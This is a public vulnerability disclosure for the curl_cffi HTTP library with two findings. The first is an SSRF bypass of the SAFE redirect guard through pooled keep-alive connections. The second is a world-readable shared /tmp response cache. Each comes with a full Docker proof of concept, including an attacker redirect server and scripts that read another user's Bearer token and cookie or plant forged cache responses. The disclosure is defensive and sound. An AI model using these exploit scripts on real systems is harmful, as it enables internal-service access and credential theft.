https://github.com/lexiforest/curl_cffi

# Finding 1: CurlFollow.SAFE redirect guard is skipped when the session reuses a pooled connection to the internal host

## Disclosure

 - 27 Dec 2026 - reported through a GitHub private security advisory, per the repository security settings
 - 29 Dec 2026 - rejected by maintainer
 - 29 Dec 2026 - disclosed

## Version

0.17.1 and 0.18.0b1 (tested)

## Summary

`allow_redirects=CurlFollow.SAFE` (or `"safe"`) is documented as SSRF protection that rejects redirects to loopback, private and link-local addresses, and `docs/security.rst` recommends one `Session(allow_redirects=CurlFollow.SAFE)` for applications that fetch URLs from users. The check runs only when libcurl opens a new socket. If the session already holds an idle keep-alive connection to an internal host and port (for example because the application called its internal API with the same session), a redirect from an attacker-controlled site to that host and port reuses the pooled connection and the check never runs. The internal service receives a complete GET request with an attacker-chosen path and query, and the response body is returned to the application. Tested on 0.17.1 and 0.18.0b1.

## Details

The guard sits in the bundled curl-impersonate libcurl at socket open time. libcurl looks up its connection pool first; on a pool hit it reuses the connection and no socket is opened, so the address check is not reached. The same redirect target is rejected on a fresh session with `curl: (7) Redirect to internal IP 10.77.0.30 rejected (SSRF protection)`.

`AsyncSession` behaves the same way. Conditions: the application uses one SAFE session both for user-supplied URLs and for calls to an internal HTTP service; the pooled connection to that exact scheme, host and port is still alive (libcurl default maximum connection age 118 s; idle 60 s worked, idle 125 s was blocked); the attacker knows or guesses the internal host and port.

## Steps to reproduce

Requires Docker with the compose plugin. Two internal Docker networks without egress: `pub` (198.51.100.0/24, stands in for the internet) and `priv` (10.77.0.0/24). The application container sits on both, the attacker site only on `pub`, the internal API only on `priv`.

1. Create the files.

```bash
mkdir -p ssrf-poc/lab/curl ssrf-poc/lab/web && cd ssrf-poc
cat > lab/curl/Dockerfile <<'EOF'
FROM python:3.12-slim
RUN pip install --no-cache-dir curl_cffi==0.17.1 && useradd -m -u 1001 victim && useradd -m -u 1002 other
WORKDIR /lab
EOF
cat > lab/web/Dockerfile <<'EOF'
FROM python:3.12-slim
WORKDIR /lab
EOF
cat > lab/web/server.py <<'EOF'
import sys, json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
MODE = sys.argv[3]
class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(s):
        print(f"[{MODE}] {s.client_address[0]}:{s.client_address[1]} {s.command} {s.path} Authorization={s.headers.get('Authorization')}", flush=True)
        if MODE == "attacker" and s.path.startswith("/r?"):
            s.send_response(302); s.send_header("Location", s.path[3:]); b = b""
        else:
            s.send_response(200); b = f"{MODE.upper()}-CANARY {s.path}".encode()
        s.send_header("Content-Length", str(len(b))); s.end_headers(); s.wfile.write(b)
    def log_message(s, *a): pass
ThreadingHTTPServer((sys.argv[1], int(sys.argv[2])), H).serve_forever()
EOF
cat > compose.yaml <<'EOF'
networks:
  pub:
    internal: true
    ipam:
      config: [{subnet: 198.51.100.0/24}]
  priv:
    internal: true
    ipam:
      config: [{subnet: 10.77.0.0/24}]
services:
  curl:
    build: lab/curl
    command: sleep infinity
    volumes: ["./lab/curl:/lab"]
    networks:
      pub: {ipv4_address: 198.51.100.10}
      priv: {ipv4_address: 10.77.0.10}
  attacker-site:
    build: lab/web
    command: python3 /lab/server.py 0.0.0.0 8080 attacker
    volumes: ["./lab/web:/lab"]
    networks:
      pub: {ipv4_address: 198.51.100.20}
  internal-api:
    build: lab/web
    command: python3 /lab/server.py 0.0.0.0 9000 internal
    volumes: ["./lab/web:/lab"]
    networks:
      priv: {ipv4_address: 10.77.0.30}
EOF
cat > lab/curl/fetcher_app.py <<'EOF'
"""Model consumer: one shared SAFE session, as docs/security.rst recommends, used for user-supplied URLs and for the app's call to its internal API."""
import sys, importlib.metadata as m
from curl_cffi import CurlFollow, requests
print("curl_cffi", m.version("curl_cffi"), flush=True)
INTERNAL = "http://10.77.0.30:9000"
ATTACKER = "http://198.51.100.20:8080"
def fetch(s, url):
    try: r = s.get(url, timeout=5); return f"{r.status_code} {r.text!r} (final url {r.url})"
    except Exception as e: return "BLOCKED: " + str(e).split(" See ")[0][:120]
s = requests.Session(allow_redirects=CurlFollow.SAFE)
print("A. control, user URL on fresh session :", fetch(s, f"{ATTACKER}/r?{INTERNAL}/admin/secrets"), flush=True)
s = requests.Session(allow_redirects=CurlFollow.SAFE)
print("B. app call to internal API           :", fetch(s, f"{INTERNAL}/health"), flush=True)
print("C. user URL, same session             :", fetch(s, f"{ATTACKER}/r?{INTERNAL}/admin/secrets"), flush=True)
EOF
cat > lab/curl/idle_test.py <<'EOF'
import time
from curl_cffi import CurlFollow, requests
I = "http://10.77.0.30:9000"; A = "http://198.51.100.20:8080"
for idle in (60, 125):
    s = requests.Session(allow_redirects=CurlFollow.SAFE)
    s.get(f"{I}/health"); time.sleep(idle)
    try: r = s.get(f"{A}/r?{I}/admin/after-{idle}s"); print(f"idle {idle}s:", r.status_code, r.text, flush=True)
    except Exception as e: print(f"idle {idle}s: BLOCKED", str(e).split(" See ")[0][:100], flush=True)
EOF
cat > lab/curl/async_app.py <<'EOF'
import asyncio, importlib.metadata as m
from curl_cffi import CurlFollow, requests
I = "http://10.77.0.30:9000"; A = "http://198.51.100.20:8080"
async def f(s, u):
    try: r = await s.get(u, timeout=5); return f"{r.status_code} {r.text!r}"
    except Exception as e: return "BLOCKED: " + str(e).split(" See ")[0][:110]
async def main():
    print("curl_cffi", m.version("curl_cffi"), "AsyncSession")
    async with requests.AsyncSession(allow_redirects=CurlFollow.SAFE) as s:
        print("A. control, fresh session :", await f(s, f"{A}/r?{I}/admin/async"))
    async with requests.AsyncSession(allow_redirects=CurlFollow.SAFE) as s:
        print("B. app internal call      :", await f(s, f"{I}/health"))
        print("C. user URL, same session :", await f(s, f"{A}/r?{I}/admin/async"))
asyncio.run(main())
EOF
```

2. Build and start.

```bash
docker compose -p ssrf-poc up -d --build
```

3. Run the model application. A is the control (fresh session), B is the application's legitimate internal call, C is the attacker URL on the same session.

```bash
T=$(date -u +%FT%TZ)
docker compose -p ssrf-poc exec -T curl python3 /lab/fetcher_app.py
```

```
curl_cffi 0.17.1
A. control, user URL on fresh session : BLOCKED: Failed to perform, curl: (7) Redirect to internal IP 10.77.0.30 rejected (SSRF protection).
B. app call to internal API           : 200 'INTERNAL-CANARY /health' (final url http://10.77.0.30:9000/health)
C. user URL, same session             : 200 'INTERNAL-CANARY /admin/secrets' (final url http://10.77.0.30:9000/admin/secrets)
```

4. Server-side view: the internal API received a full `GET /admin/secrets` on the same client port as the `/health` call.

```bash
docker compose -p ssrf-poc logs --no-log-prefix --since $T internal-api
docker compose -p ssrf-poc logs --no-log-prefix --since $T attacker-site
```

```
[internal] 10.77.0.10:48850 GET /health Authorization=None
[internal] 10.77.0.10:48850 GET /admin/secrets Authorization=None
[attacker] 198.51.100.10:55734 GET /r?http://10.77.0.30:9000/admin/secrets Authorization=None
[attacker] 198.51.100.10:55738 GET /r?http://10.77.0.30:9000/admin/secrets Authorization=None
```

5. Window of exposure (about 3 minutes):

```bash
docker compose -p ssrf-poc exec -T curl python3 /lab/idle_test.py
```

```
idle 60s: 200 INTERNAL-CANARY /admin/after-60s
idle 125s: BLOCKED Failed to perform, curl: (7) Redirect to internal IP 10.77.0.30 rejected (SSRF protection).
```

6. Same result on 0.18.0b1:

```bash
mkdir -p lab/curl/wheels
docker run --rm -v "$PWD/lab/curl/wheels:/w" python:3.12-slim pip download -q --no-deps -d /w curl_cffi==0.18.0b1
docker compose -p ssrf-poc exec -T curl sh -c 'pip install -q --no-deps --no-index --target /opt/cc18 /lab/wheels/curl_cffi-0.18.0b1-*.whl'
docker compose -p ssrf-poc exec -T -e PYTHONPATH=/opt/cc18 curl python3 /lab/fetcher_app.py
```

```
curl_cffi 0.18.0b1
A. control, user URL on fresh session : BLOCKED: Failed to perform, curl: (7) Redirect to internal IP 10.77.0.30 rejected (SSRF protection).
B. app call to internal API           : 200 'INTERNAL-CANARY /health' (final url http://10.77.0.30:9000/health)
C. user URL, same session             : 200 'INTERNAL-CANARY /admin/secrets' (final url http://10.77.0.30:9000/admin/secrets)
```

7. `AsyncSession`, 0.17.1:

```bash
docker compose -p ssrf-poc exec -T curl python3 /lab/async_app.py
```

```
curl_cffi 0.17.1 AsyncSession
A. control, fresh session : BLOCKED: Failed to perform, curl: (7) Redirect to internal IP 10.77.0.30 rejected (SSRF protection).
B. app internal call      : 200 'INTERNAL-CANARY /health'
C. user URL, same session : 200 'INTERNAL-CANARY /admin/async'
```

Observed: the redirect to 10.77.0.30 is followed and the internal response returned when a pooled connection exists. Expected: the redirect is rejected as in the fresh-session control.

## Impact

An application that follows the documented recommendation (one SAFE session for URLs from users) and also uses that session for internal HTTP calls loses the SSRF protection for every internal host and port it has talked to within the last ~2 minutes. An attacker who submits a URL to a site under their control can make the application send a GET request with an attacker-chosen path and query to that internal service and, where the application shows fetched content, read the response. `Authorization` is not forwarded on the cross-host redirect, so the reach is what the internal service exposes to unauthenticated requests from the application host.

## Suggested fix

- Run the internal-address check on every redirect hop, including when a pooled connection is selected, not only in `cf_socket_open`.
- Alternatively, in SAFE mode, do not reuse pooled connections for redirect hops (fresh connection for the redirected transfer).
- Until fixed, document that a SAFE session must not be shared with requests to internal hosts.

## CWE

CWE-918: Server-Side Request Forgery (SSRF).

## CVSS

CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:N/A:N (6.8 Medium). Same vector as GHSA-qw2m-4pqf-rmpp with attack complexity High for the pooled-connection precondition.

# Finding 2: default response cache in a shared /tmp directory exposes request credentials to other local users and accepts planted responses

## Disclosure

 - 27 Dec 2026 - reported through a GitHub private security advisory, per the repository security settings
 - 29 Dec 2026 - rejected by maintainer
 - 29 Dec 2026 - disclosed

## Version

0.17.1 and 0.18.0b1 (tested)

## Summary

`Session(cache=...)` without an explicit path stores cached responses in `<tempdir>/curl_cffi_cache`, one fixed directory shared by every user of the host. The directory and the HAR files are created with the process umask, so other local users can read them, and each file stores the full request headers, including `Authorization` and `Cookie`. A second local user can also create the directory first, plant a cache file under a predictable name, and the victim's next request for that URL is answered from the planted file (status, body and `Set-Cookie`) with no request to the server. Tested on 0.17.1 and 0.18.0b1.

## Details

`curl_cffi/requests/cache.py`:

```python
class FileCacheBackend(CacheBackend):
    def __init__(self, *, expires, path=None, methods=None, ignored=None):
        ...
        self.path = Path(path) if path is not None else self._default_path()
        self.path.mkdir(parents=True, exist_ok=True)

    @staticmethod
    def _default_path() -> Path:
        return Path(tempfile.gettempdir()) / "curl_cffi_cache"
```

- `mkdir(..., exist_ok=True)` accepts a directory that already exists and is owned by another user, with any mode.
- `_write_payload()` opens the file with default permissions (umask dependent, world-readable with the usual 022 or 002).
- `CacheBackend.set()` writes a HAR entry whose `request.headers` holds every request header, although the cache key does not use them.
- `_cache_key()` is `sha256(json({"method", "url", "body": sha256(body)}))`, so anyone who knows the URL can compute the file name.
- On read, `_read_payload()` only checks that the JSON parses and has a timestamp; the file owner is not checked.

`Session(cache=600)` is the form shown in `docs/advanced.rst`.

## Steps to reproduce

Requires Docker with the compose plugin. Everything runs on internal Docker networks with no egress.

1. Create the files.

```bash
mkdir -p cc-poc/lab/curl cc-poc/lab/web && cd cc-poc
cat > lab/curl/Dockerfile <<'EOF'
FROM python:3.12-slim
RUN pip install --no-cache-dir curl_cffi==0.17.1 && useradd -m -u 1001 victim && useradd -m -u 1002 other
WORKDIR /lab
EOF
cat > lab/web/Dockerfile <<'EOF'
FROM python:3.12-slim
WORKDIR /lab
EOF
cat > lab/web/server.py <<'EOF'
import sys, json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
MODE = sys.argv[3]
class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(s):
        print(f"[{MODE}] {s.client_address[0]}:{s.client_address[1]} {s.command} {s.path} Authorization={s.headers.get('Authorization')}", flush=True)
        if MODE == "attacker" and s.path.startswith("/r?"):
            s.send_response(302); s.send_header("Location", s.path[3:]); b = b""
        else:
            s.send_response(200); b = f"{MODE.upper()}-CANARY {s.path}".encode()
        s.send_header("Content-Length", str(len(b))); s.end_headers(); s.wfile.write(b)
    def log_message(s, *a): pass
ThreadingHTTPServer((sys.argv[1], int(sys.argv[2])), H).serve_forever()
EOF
cat > compose.yaml <<'EOF'
networks:
  pub:
    internal: true
    ipam:
      config: [{subnet: 198.51.100.0/24}]
  priv:
    internal: true
    ipam:
      config: [{subnet: 10.77.0.0/24}]
services:
  curl:
    build: lab/curl
    command: sleep infinity
    volumes: ["./lab/curl:/lab"]
    networks:
      pub: {ipv4_address: 198.51.100.10}
      priv: {ipv4_address: 10.77.0.10}
  internal-api:
    build: lab/web
    command: python3 /lab/server.py 0.0.0.0 9000 internal
    volumes: ["./lab/web:/lab"]
    networks:
      priv: {ipv4_address: 10.77.0.30}
EOF
cat > lab/curl/victim.py <<'EOF'
import os, importlib.metadata as m
from curl_cffi import Session
print("victim uid", os.getuid(), "curl_cffi", m.version("curl_cffi"))
with Session(cache=600) as s:
    r = s.get("http://10.77.0.30:9000/v1/profile", headers={"Authorization": "Bearer VICTIM-SECRET-TOKEN", "Cookie": "session=VICTIM-SESSION-COOKIE"})
    print("victim got:", r.status_code, r.text, "| set cookies:", dict(s.cookies))
EOF
cat > lab/curl/other.py <<'EOF'
"""Second local user. Standard library only. read: read the victim's cache. plant: create the cache dir first and plant a response."""
import sys, os, json, hashlib, glob, datetime, base64, tempfile
d = os.path.join(tempfile.gettempdir(), "curl_cffi_cache")
print("other uid", os.getuid())
if sys.argv[1] == "read":
    st = os.stat(d); print("dir", d, "owner uid", st.st_uid, "mode", oct(st.st_mode & 0o777))
    for f in glob.glob(d + "/*.json"):
        e = json.load(open(f))["log"]["entries"][0]
        hs = {h["name"]: h["value"] for h in e["request"]["headers"] if h["name"].lower() in ("authorization", "cookie")}
        print("read", f, oct(os.stat(f).st_mode & 0o777), hs, base64.b64decode(e["response"]["content"]["text"]))
else:
    os.mkdir(d); os.chmod(d, 0o777)
    url = "http://10.77.0.30:9000/v1/profile"
    raw = json.dumps({"method": "GET", "url": url, "body": hashlib.sha256(b"").hexdigest()}, separators=(",", ":"), sort_keys=True)
    b = b'{"role":"admin","note":"PLANTED-BY-OTHER-USER"}'
    entry = {"startedDateTime": datetime.datetime.now(datetime.timezone.utc).isoformat(),
             "response": {"status": 200, "headers": [{"name": "Set-Cookie", "value": "sid=attacker"}], "content": {"text": base64.b64encode(b).decode()}}}
    p = d + "/" + hashlib.sha256(raw.encode()).hexdigest() + ".json"
    json.dump({"log": {"entries": [entry]}}, open(p, "w")); os.chmod(p, 0o644); print("planted", p)
EOF
cat > lab/curl/cache_poc.sh <<'EOF'
#!/bin/bash
# run as root inside the container; switches to two unprivileged users with su
export PP=${PP:-}
rm -rf /tmp/curl_cffi_cache
echo "== 1. control: victim with a private cache path (FileCacheBackend(path=~/.cache))"
su victim -c 'PYTHONPATH=$PP python3 -c "
from datetime import timedelta; from curl_cffi import Session, FileCacheBackend; import os
p=os.path.expanduser(\"~/.cache/cc\"); os.makedirs(p, mode=0o700, exist_ok=True)
with Session(cache=FileCacheBackend(expires=timedelta(minutes=10), path=p)) as s:
    print(\"victim got:\", s.get(\"http://10.77.0.30:9000/v1/profile\", headers={\"Authorization\": \"Bearer VICTIM-SECRET-TOKEN\"}).text)
"'
su other -c 'ls -la /home/victim/.cache/cc 2>&1 | head -3; ls /tmp/curl_cffi_cache 2>&1'
echo "== 2. victim with the default Session(cache=600)"
su victim -c 'PYTHONPATH=$PP python3 /lab/victim.py'
echo "== 3. other user reads the victim cache"
su other -c 'PYTHONPATH=$PP python3 /lab/other.py read'
rm -rf /tmp/curl_cffi_cache
echo "== 4. other user creates /tmp/curl_cffi_cache first and plants a response"
su other -c 'PYTHONPATH=$PP python3 /lab/other.py plant'
echo "== 5. victim makes the same request"
su victim -c 'PYTHONPATH=$PP python3 /lab/victim.py'
EOF
```

2. Build and start.

```bash
docker compose -p cc-poc up -d --build curl internal-api
```

3. Run the PoC. Step 1 is the control (private cache path), steps 2 and 3 show the read, steps 4 and 5 show the planted response.

```bash
docker compose -p cc-poc exec -T curl bash /lab/cache_poc.sh
```

```
== 1. control: victim with a private cache path (FileCacheBackend(path=~/.cache))
victim got: INTERNAL-CANARY /v1/profile
ls: cannot access '/home/victim/.cache/cc': Permission denied
ls: cannot access '/tmp/curl_cffi_cache': No such file or directory
== 2. victim with the default Session(cache=600)
victim uid 1001 curl_cffi 0.17.1
victim got: 200 INTERNAL-CANARY /v1/profile | set cookies: {}
== 3. other user reads the victim cache
other uid 1002
dir /tmp/curl_cffi_cache owner uid 1001 mode 0o775
read /tmp/curl_cffi_cache/85b64736c88e217262c7fc2b360d5debdb817403b641302d30a2a262dc438abd.json 0o664 {'Authorization': 'Bearer VICTIM-SECRET-TOKEN', 'Cookie': 'session=VICTIM-SESSION-COOKIE'} b'INTERNAL-CANARY /v1/profile'
== 4. other user creates /tmp/curl_cffi_cache first and plants a response
other uid 1002
planted /tmp/curl_cffi_cache/85b64736c88e217262c7fc2b360d5debdb817403b641302d30a2a262dc438abd.json
== 5. victim makes the same request
victim uid 1001 curl_cffi 0.17.1
victim got: 200 {"role":"admin","note":"PLANTED-BY-OTHER-USER"} | set cookies: {'sid': 'attacker'}
```

The mode 0664/0775 comes from the Debian default umask 002 under `su`; with umask 022 the files are 0644, still readable by every user.

4. The server logs one request for step 1 and one for step 2, and none for step 5.

```bash
docker compose -p cc-poc logs --no-log-prefix internal-api
```

```
[internal] 10.77.0.10:37396 GET /v1/profile Authorization=Bearer VICTIM-SECRET-TOKEN
[internal] 10.77.0.10:54190 GET /v1/profile Authorization=Bearer VICTIM-SECRET-TOKEN
```

5. Same result on the 0.18.0b1 pre-release:

```bash
mkdir -p lab/curl/wheels
docker run --rm -v "$PWD/lab/curl/wheels:/w" python:3.12-slim pip download -q --no-deps -d /w curl_cffi==0.18.0b1
docker compose -p cc-poc exec -T curl sh -c 'pip install -q --no-deps --no-index --target /opt/cc18 /lab/wheels/curl_cffi-0.18.0b1-*.whl'
docker compose -p cc-poc exec -T -e PP=/opt/cc18 curl bash /lab/cache_poc.sh 2>&1 | grep -v "^ls"
```

```
== 1. control: victim with a private cache path (FileCacheBackend(path=~/.cache))
victim got: INTERNAL-CANARY /v1/profile
== 2. victim with the default Session(cache=600)
victim uid 1001 curl_cffi 0.18.0b1
victim got: 200 INTERNAL-CANARY /v1/profile | set cookies: {}
== 3. other user reads the victim cache
other uid 1002
dir /tmp/curl_cffi_cache owner uid 1001 mode 0o775
read /tmp/curl_cffi_cache/85b64736c88e217262c7fc2b360d5debdb817403b641302d30a2a262dc438abd.json 0o664 {'Authorization': 'Bearer VICTIM-SECRET-TOKEN', 'Cookie': 'session=VICTIM-SESSION-COOKIE'} b'INTERNAL-CANARY /v1/profile'
== 4. other user creates /tmp/curl_cffi_cache first and plants a response
other uid 1002
planted /tmp/curl_cffi_cache/85b64736c88e217262c7fc2b360d5debdb817403b641302d30a2a262dc438abd.json
== 5. victim makes the same request
victim uid 1001 curl_cffi 0.18.0b1
victim got: 200 {"role":"admin","note":"PLANTED-BY-OTHER-USER"} | set cookies: {'sid': 'attacker'}
```

Observed: another local user reads the victim's Bearer token and session cookie, and a pre-created directory lets that user decide the victim's response. Expected: the cache is private to the user that wrote it, as in the control with a 0700 path.

## Impact

Preconditions: a host where several users or services share one `/tmp` (shared servers, CI runners, multi-user workstations; services with systemd `PrivateTmp=` or one container per user are not affected), and an application that enables the cache with `Session(cache=<seconds or timedelta>)` without `path=`.

- Confidentiality: when the application runs with the common 022 or 002 umask (curl_cffi sets no file mode, so the umask decides), any other local user can read every cached request's `Authorization` and `Cookie` headers and the cached response bodies, and reuse those credentials against the upstream API. With umask 077 the directory is 0700 and this read fails; the planting half below does not depend on the umask.
- Integrity: if the other user creates `curl_cffi_cache` before the victim's first cached request (for example after a reboot clears `/tmp`), that user decides what the victim's application receives for any URL whose method, URL and body are known: status, body and `Set-Cookie`, with no network request at all.

## Suggested fix

- Default to a per-user cache directory (for example under `platformdirs.user_cache_dir()`, or `tempfile.gettempdir()/curl_cffi_cache-<uid>`), create it with mode 0700, and refuse to use it if it is not owned by the current user or is group/world writable.
- Create cache files with mode 0600.
- Do not store request headers in the HAR entry, or at least drop `Authorization`, `Cookie` and `Proxy-Authorization`.

## CWE

CWE-379: Creation of Temporary File in Directory with Insecure Permissions (also CWE-732).

## CVSS

CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N (6.1 Medium). Other local users read the victim's credentials (C:H) and can forge cached responses when they create the directory first (I:L).
